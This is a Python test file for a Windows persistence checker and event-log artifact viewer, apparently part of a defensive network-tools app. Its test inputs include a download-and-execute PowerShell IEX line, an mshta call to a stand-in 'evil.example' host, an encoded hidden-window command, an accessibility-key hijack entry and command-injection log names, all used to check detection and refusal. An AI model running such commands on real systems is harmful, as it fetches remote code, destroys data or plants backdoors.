"""Windows artifact viewer and persistence check: the decision logic, and both tools end to end with canned
PowerShell output (the real commands only run on Windows)."""

import time

from fastapi.testclient import TestClient

from networktools import artifacts as A
from networktools import config
from networktools.main import create_app
from networktools.plugins import base, windows_artifacts

ENV = {"SystemRoot": "C:\\Windows", "ProgramFiles": "C:\\Program Files", "APPDATA": "C:\\Users\\m\\AppData\\Roaming"}
FILES = {"c:\\windows\\system32\\ctfmon.exe", "c:\\program files\\foo bar\\app.exe", "c:\\windows\\system32\\rundll32.exe",
         "c:\\windows\\system32\\shell32.dll", "c:\\windows\\system32\\wscript.exe"}


def exists(p):
    return p.lower() in FILES


def res(cmd):
    return A.resolve(cmd, ENV, exists)


def test_resolve_commands():
    assert res("C:\\Program Files\\Foo Bar\\app.exe -min") == {
        "image": "C:\\Program Files\\Foo Bar\\app.exe", "target": "", "file": "C:\\Program Files\\Foo Bar\\app.exe", "args": "-min"}
    assert res('"%ProgramFiles%\\Foo Bar\\app.exe" /bg')["image"] == "C:\\Program Files\\Foo Bar\\app.exe"
    assert res("ctfmon.exe")["image"] == "C:\\Windows\\System32\\ctfmon.exe"
    r = res("rundll32.exe shell32.dll,Control_RunDLL")
    assert r["image"].endswith("rundll32.exe") and r["file"] == "C:\\Windows\\System32\\shell32.dll"
    assert res("\\SystemRoot\\System32\\drivers\\acpi.sys")["file"] == "C:\\Windows\\System32\\drivers\\acpi.sys"
    assert res("system32\\DRIVERS\\foo.sys")["file"] == "C:\\Windows\\system32\\DRIVERS\\foo.sys"
    assert res("\\??\\C:\\Windows\\x.sys")["file"] == "C:\\Windows\\x.sys"
    assert res('wscript.exe //B "C:\\Users\\Public\\a.vbs"')["file"] == "C:\\Users\\Public\\a.vbs"
    assert res('powershell.exe -ExecutionPolicy Bypass -File "C:\\Tools\\x.ps1"')["file"] == "C:\\Tools\\x.ps1"
    assert res("cmd.exe /c C:\\Tools\\go.bat arg")["file"] == "C:\\Tools\\go.bat"
    assert res("mshta.exe https://evil.example/x.hta")["target"] == ""
    # no file on disk to probe: the first thing ending in a program extension wins
    assert res("C:\\Apps\\My Tool\\tool.exe --tray")["image"] == "C:\\Apps\\My Tool\\tool.exe"


def judge(cmd, category="Run keys", **kw):
    e = A.judge({"category": category, "name": kw.pop("name", "x"), "command": cmd, **res(cmd), **kw})
    return e["verdict"], {f["short"] for f in e["flags"]}


def test_judging():
    assert judge("C:\\Program Files\\Foo Bar\\app.exe", sig_status="Valid", signer="Foo Inc") == ("ok", set())
    v, f = judge("%APPDATA%\\x\\y.exe", sig_status="NotSigned")
    assert v == "warn" and f == {"Unsigned", "User folder"}
    v, f = judge("powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA", sig_status="Valid", signer="Microsoft Windows")
    assert v == "bad" and {"Encoded command", "Hidden window", "Script host"} <= f
    v, f = judge("powershell -c IEX (New-Object Net.WebClient).DownloadString('http://x/y')")
    assert v == "bad" and "Downloads" in f
    assert judge("C:\\Windows\\System32\\cmd.exe", category="Image hijack", sig_status="Valid")[0] == "bad"
    assert judge("explorer.exe", category="Winlogon", name="Shell", sig_status="Valid") == ("ok", set())
    assert judge("explorer.exe, C:\\Users\\Public\\x.exe", category="Winlogon", name="Shell")[0] == "bad"
    assert "File missing" in judge("C:\\Gone\\old.exe", missing=True)[1]
    assert "Signature broken" in judge("C:\\Program Files\\Foo Bar\\app.exe", sig_status="HashMismatch")[1]
    assert "Unquoted path" in judge("C:\\Program Files\\Foo Bar\\app.exe -svc", category="Services", sig_status="Valid")[1]
    assert "Unquoted path" not in judge('"C:\\Program Files\\Foo Bar\\app.exe" -svc', category="Services", sig_status="Valid")[1]
    ms = A.judge({"category": "Services", "name": "s", "command": "x", "file": "C:\\Windows\\System32\\a.dll", "image": "",
                  "sig_status": "Valid", "signer": "Microsoft Windows"})
    assert ms["microsoft"] and ms["verdict"] == "ok"
    assert not A.is_user_place("C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MsMpEng.exe")
    assert A.is_user_place("C:\\ProgramData\\Updater\\u.exe")


def test_logons():
    def ev(eid, t, **d):
        return {"Id": eid, "Time": t, "Data": d}

    raw = [ev(4624, "2026-12-14T10:00:00", TargetUserName="mike", TargetDomainName="PC", LogonType="10", IpAddress="192.168.1.50"),
           ev(4624, "2026-12-14T10:01:00", TargetUserName="SYSTEM", TargetDomainName="NT AUTHORITY", LogonType="5", IpAddress="-")]
    raw += [ev(4625, f"2026-12-14T09:0{i}:00", TargetUserName="admin", LogonType="3", IpAddress="203.0.113.9",
               Status="0xc000006d", SubStatus="0xC0000064") for i in range(6)]
    raw.append(ev(4625, "2026-12-14T09:30:00", TargetUserName="mike", LogonType="2", IpAddress="127.0.0.1",
                  Status="0xc000006d", SubStatus="0xc000006a"))
    rows = [A.logon_row(e) for e in raw]
    assert rows[0]["user"] == "PC\\mike" and rows[0]["logon_type"] == "Remote Desktop" and rows[0]["source_ip"] == "192.168.1.50"
    assert A.is_system_account(rows[1]["account"]) and A.is_system_account("DESKTOP1$") and not A.is_system_account("mike")
    assert rows[2]["reason"] == "No such user" and not rows[2]["ok"]
    assert rows[-1]["reason"] == "Wrong password" and rows[-1]["source_ip"] == "this PC"
    s = A.logon_summary(rows)
    assert s["failed"] == 7 and s["succeeded"] == 2 and s["remote"] == 1
    top = s["failed_groups"][0]
    assert (top["source"], top["account"], top["count"], top["suspicious"]) == ("203.0.113.9", "admin", 6, True)
    assert top["first"] == "2026-12-14T09:00:00" and top["last"] == "2026-12-14T09:05:00" and top["reasons"] == "No such user ×6"


def test_small_helpers():
    assert A.install_date("20251103") == "2025-11-03" and A.install_date("3/4/2024") == "3/4/2024" and A.install_date(None) == ""
    assert A.safe_log_names("System, Microsoft-Windows-Windows Defender/Operational") == [
        "System", "Microsoft-Windows-Windows Defender/Operational"]
    assert A.safe_log_names("") == ["System", "Application"]
    try:
        A.safe_log_names("System'; Remove-Item C:\\")
        raise AssertionError("should refuse")
    except ValueError:
        pass
    assert A.signer_name("CN=Google LLC, O=Google LLC, L=Mountain View, C=US") == "Google LLC"
    assert A.signer_name('CN="Acme, Inc.", O=Acme') == "Acme, Inc."
    assert A.clip("a\n  b", 10) == "a b" and A.clip("x" * 20, 5) == "xxxx…"


# ---- both tools end to end, with PowerShell replaced by canned answers ------------------------------------------
def fake_powershell(calls):
    async def powershell(self, script, *, timeout=120, show=True):
        calls.append(script)
        if "Get-WinEvent -FilterHashtable @{LogName=$log" in script:
            return [{"Time": "2026-12-14T08:00:00", "LogName": "System", "Id": 7000, "Level": "Error",
                     "ProviderName": "Service Control Manager", "Message": "The Foo service failed to start."}]
        if "Get-LocalUser" in script:
            return [{"Name": "mike", "Enabled": True, "LastLogon": "2026-12-14T07:00:00"}]
        if "LogName='Security'" in script:
            return [{"Id": 4625, "Time": "2026-12-14T09:00:00", "Data": {"TargetUserName": "admin", "LogonType": "3",
                                                                          "IpAddress": "10.0.0.9", "SubStatus": "0xc000006a"}}]
        if "Win32_Service | Select-Object" in script:
            return [{"Name": "Foo", "DisplayName": "Foo Service", "State": "Running", "StartMode": "Auto", "StartName": "LocalSystem",
                     "PathName": "C:\\Program Files\\Foo Bar\\app.exe -svc", "ProcessId": 1234}]
        if "Get-ScheduledTaskInfo" in script and "Add-Entry" not in script:
            return [{"Path": "\\", "Name": "Updater", "State": "Ready", "RunAs": "mike",
                     "Actions": "C:\\Users\\mike\\AppData\\Local\\u.exe /check", "Triggers": "Logon", "LastResult": 267011}]
        if "Win32_StartupCommand" in script:
            return [{"Name": "OneDrive", "Command": '"C:\\Users\\mike\\AppData\\Local\\OneDrive\\OneDrive.exe" /background',
                     "Location": "HKU\\...\\Run", "User": "PC\\mike"}]
        if "Uninstall" in script:
            return [{"DisplayName": "Wireshark", "DisplayVersion": "4.4.2", "Publisher": "Wireshark Foundation", "InstallDate": "20261201",
                     "EstimatedSize": 204800, "Scope": "All users"},
                    {"DisplayName": "Wireshark", "DisplayVersion": "4.4.2", "Scope": "32-bit"}]
        if "Add-Entry" in script:
            return [{"Category": "Run keys", "Location": "HKCU:\\...\\Run", "Name": "Updater",
                     "Command": "C:\\Users\\mike\\AppData\\Roaming\\up\\up.exe -q", "Enabled": True},
                    {"Category": "Services", "Location": "HKLM:\\...", "Name": "Spooler (Print Spooler)",
                     "Command": "C:\\Windows\\System32\\spoolsv.exe", "Enabled": True},
                    {"Category": "Image hijack", "Location": "IFEO", "Name": "sethc.exe", "Command": "C:\\Windows\\System32\\cmd.exe",
                     "Enabled": True},
                    {"Category": "WMI", "Location": "root\\subscription", "Name": "Evil", "Command": "script: VBScript inline",
                     "Enabled": True}]
        if "Get-AuthenticodeSignature" in script:
            return [{"Path": "C:\\Users\\mike\\AppData\\Roaming\\up\\up.exe", "Exists": True, "Status": "NotSigned",
                     "Sha256": "AB" * 32},
                    {"Path": "C:\\Windows\\System32\\spoolsv.exe", "Exists": True, "Status": "Valid",
                     "Signer": "CN=Microsoft Windows, O=Microsoft Corporation", "OS": True, "Sha256": "CD" * 32},
                    {"Path": "C:\\Windows\\System32\\cmd.exe", "Exists": True, "Status": "Valid",
                     "Signer": "CN=Microsoft Windows, O=Microsoft Corporation", "OS": True}]
        raise AssertionError("unexpected script: " + script[:200])
    return powershell


def run(tmp_path, monkeypatch, tool, params):
    calls = []
    monkeypatch.setattr(base.JobContext, "powershell", fake_powershell(calls))
    monkeypatch.setattr(config, "IS_WINDOWS", True)
    monkeypatch.setattr(config, "is_admin", lambda: True)
    monkeypatch.setattr(config, "data_dir", lambda: tmp_path)
    monkeypatch.setattr(windows_artifacts, "_missing", lambda p: False)
    with TestClient(create_app(db_path=tmp_path / "a.db", token="t")) as c:
        c.headers["x-nt-token"] = "t"
        job = c.post("/api/jobs", json={"tool": tool, "params": params}).json()
        end = time.time() + 15
        while time.time() < end and c.get(f"/api/jobs/{job['id']}").json()["status"] == "running":
            time.sleep(0.05)
        j = c.get(f"/api/jobs/{job['id']}").json()
    assert j["status"] == "done", j
    return j, [e["data"]["value"] for e in j["events"] if e["kind"] == "data"][-1], calls


def test_artifacts_job(tmp_path, monkeypatch):
    j, d, calls = run(tmp_path, monkeypatch, "windows_artifacts", {})
    assert d["events"][0]["id"] == 7000 and "Level=@(1,2,3)" in calls[0] and "'System','Application'" in calls[0]
    assert d["logons"][0]["reason"] == "Wrong password" and d["logon_summary"]["failed"] == 1
    assert d["users"][0]["name"] == "mike"
    assert {f["short"] for f in d["services"][0]["flags"]} == {"Unquoted path"}
    t = d["tasks"][0]
    assert t["last_result"] == "0x00041303" and {f["short"] for f in t["flags"]} == {"User folder"}
    assert "-notlike '\\Microsoft\\*'" in [c for c in calls if "Get-ScheduledTask" in c][0]
    assert d["startup"][0]["file"].endswith("OneDrive.exe")
    assert len(d["software"]) == 1 and d["software"][0]["installed"] == "2026-12-01" and d["software"][0]["size_mb"] == 200.0
    assert j["summary"] == "1 events, 1 sign-in events, 1 services, 1 tasks, 1 startup items, 1 programs"


def test_artifacts_refuses_odd_log_name(tmp_path, monkeypatch):
    calls = []
    monkeypatch.setattr(base.JobContext, "powershell", fake_powershell(calls))
    monkeypatch.setattr(config, "IS_WINDOWS", True)
    with TestClient(create_app(db_path=tmp_path / "a.db", token="t")) as c:
        c.headers["x-nt-token"] = "t"
        job = c.post("/api/jobs", json={"tool": "windows_artifacts", "params": {"logs": "System';calc"}}).json()
        end = time.time() + 10
        while time.time() < end and c.get(f"/api/jobs/{job['id']}").json()["status"] == "running":
            time.sleep(0.05)
        j = c.get(f"/api/jobs/{job['id']}").json()
    assert j["status"] == "failed" and "not a valid event log name" in j["error"] and not calls


def test_autoruns_job(tmp_path, monkeypatch):
    j, d, calls = run(tmp_path, monkeypatch, "persistence_check", {})
    names = [e["name"] for e in d["entries"]]
    assert "Spooler (Print Spooler)" not in names  # Microsoft-signed with nothing wrong is hidden by default
    assert names[:2] == ["sethc.exe", "Updater"] or names[:2] == ["Updater", "sethc.exe"]
    up = next(e for e in d["entries"] if e["name"] == "Updater")
    assert up["verdict"] == "warn" and up["sha256"] == "AB" * 32 and {f["short"] for f in up["flags"]} == {"Unsigned", "User folder"}
    assert next(e for e in d["entries"] if e["name"] == "sethc.exe")["verdict"] == "bad"
    assert next(e for e in d["entries"] if e["name"] == "Evil")["verdict"] == "warn"
    s = d["summary"]
    assert (s["total"], s["bad"], s["hidden_microsoft"], s["unsigned"]) == (4, 1, 1, 1)
    assert "if ($false) { Get-CimInstance Win32_SystemDriver" in calls[0]  # drivers left out by default
    assert not list(tmp_path.glob("nt-autoruns-*.json"))  # the path list is cleaned up
    j2, d2, _ = run(tmp_path, monkeypatch, "persistence_check", {"hide_microsoft": False})
    assert "Spooler (Print Spooler)" in [e["name"] for e in d2["entries"]]


def test_multiline_powershell_uses_a_script_file(tmp_path, monkeypatch):
    import asyncio

    seen = {}

    async def fake_run(self, argv, **kw):
        seen["argv"] = argv
        seen["text"] = open(argv[-1], encoding="utf-8-sig").read()
        return 0, '[{"a": 1}]'

    monkeypatch.setattr(base.JobContext, "run_process", fake_run)
    monkeypatch.setattr(config, "data_dir", lambda: tmp_path)
    from networktools.db import Database

    async def emit(kind, value):
        pass

    ctx = base.JobContext("j1", Database(tmp_path / "x.db"), emit)
    out = asyncio.run(ctx.powershell("$x = 1\n$x | ConvertTo-Json"))
    assert out == [{"a": 1}] and seen["argv"][-2] == "-File" and seen["text"].endswith("$x = 1\n$x | ConvertTo-Json")
    assert not list((tmp_path / "scripts").glob("*.ps1"))


def test_powershell_json_scripts_are_piped_correctly():
    """A foreach statement cannot be piped (PowerShell: "An empty pipe element is not allowed"), and the signature
    check must print JSON, not PowerShell's text list."""
    import shutil
    import subprocess
    from networktools.plugins import windows_artifacts as W
    assert W.CHECK.rstrip().endswith("| ConvertTo-Json -Depth 3") and "@(foreach ($p in $paths)" in W.CHECK
    pwsh = shutil.which("pwsh")
    if not pwsh:
        return
    import tempfile
    for script in (W.CHECK.replace("__FILE__", "x.json").replace("__HASH__", "$true"),
                   W.COLLECT.replace("__DRIVERS__", "$true").replace("__ALLTASKS__", "$true")):
        with tempfile.NamedTemporaryFile("w", suffix=".ps1", delete=False) as fh:
            fh.write(script)
        code = f"$e=$null; [void][System.Management.Automation.Language.Parser]::ParseFile('{fh.name}',[ref]$null,[ref]$e); $e.Count"
        out = subprocess.run([pwsh, "-NoProfile", "-Command", code], capture_output=True, text=True, timeout=60)
        assert out.stdout.strip() == "0", out.stdout + out.stderr


def test_upnp_label():
    from networktools.recon import upnp_label
    assert upnp_label({"modelName": "Archer GE650", "manufacturer": "TP-Link Systems Inc."}) == "TP-Link Archer GE650"
    assert upnp_label({"friendlyName": "Living room TV", "modelName": "X"}) == "Living room TV"
    assert upnp_label({"modelName": "TP-Link Deco"}) == "TP-Link Deco"
    assert upnp_label(None) is None and upnp_label({}) is None
